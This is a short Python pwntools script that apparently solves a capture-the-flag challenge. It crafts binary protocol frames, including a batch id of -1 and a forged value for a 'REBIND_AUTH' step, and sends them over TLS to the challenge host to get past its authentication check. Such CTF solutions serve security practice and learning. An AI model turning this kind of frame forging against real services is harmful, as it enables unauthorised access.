#!/usr/bin/env python3
from pwn import *

MASK = (1 << 64) - 1


def rol(v, n):
    v &= MASK
    return ((v << n) | (v >> (64 - n))) & MASK


def frame(op, flags, slot, batch_id_u16, qword_val):
    import struct
    b = bytearray(16)
    b[0] = op & 0xff
    b[1] = flags & 0xff
    b[2] = slot & 0xff
    b[3] = 0
    b[4] = batch_id_u16 & 0xff
    b[5] = (batch_id_u16 >> 8) & 0xff
    b[6] = 0
    b[7] = 0
    b[8:16] = struct.pack('<Q', qword_val & MASK)
    return b.hex()


CONST = 0x517cc1b727220a95
TARGET = 0x414c4348454d5921

X = 0
Y1 = rol(CONST ^ X, 7) ^ TARGET

frames = [
    frame(1, 0, 0, 0, X),          # INIT_SLOT slot0, X=0
    frame(2, 0x81, 0, 0xFFFF, 0),  # DRAIN_BATCH slot0, flags=0x81, batch_id=-1
    frame(3, 0, 0, 0, Y1),         # REBIND_AUTH slot0, Y1
    frame(1, 0, 1, 0, 0),          # filler: INIT_SLOT slot1 (harmless)
]

host = args.HOST or 'ymhnrlgblpsmjvju.t.ctf.tg'
port = int(args.PORT or 1337)

p = remote(host, port, ssl=True)
for f in frames:
    p.sendline(f.encode())

print(p.recvall(timeout=5).decode(errors='replace'))
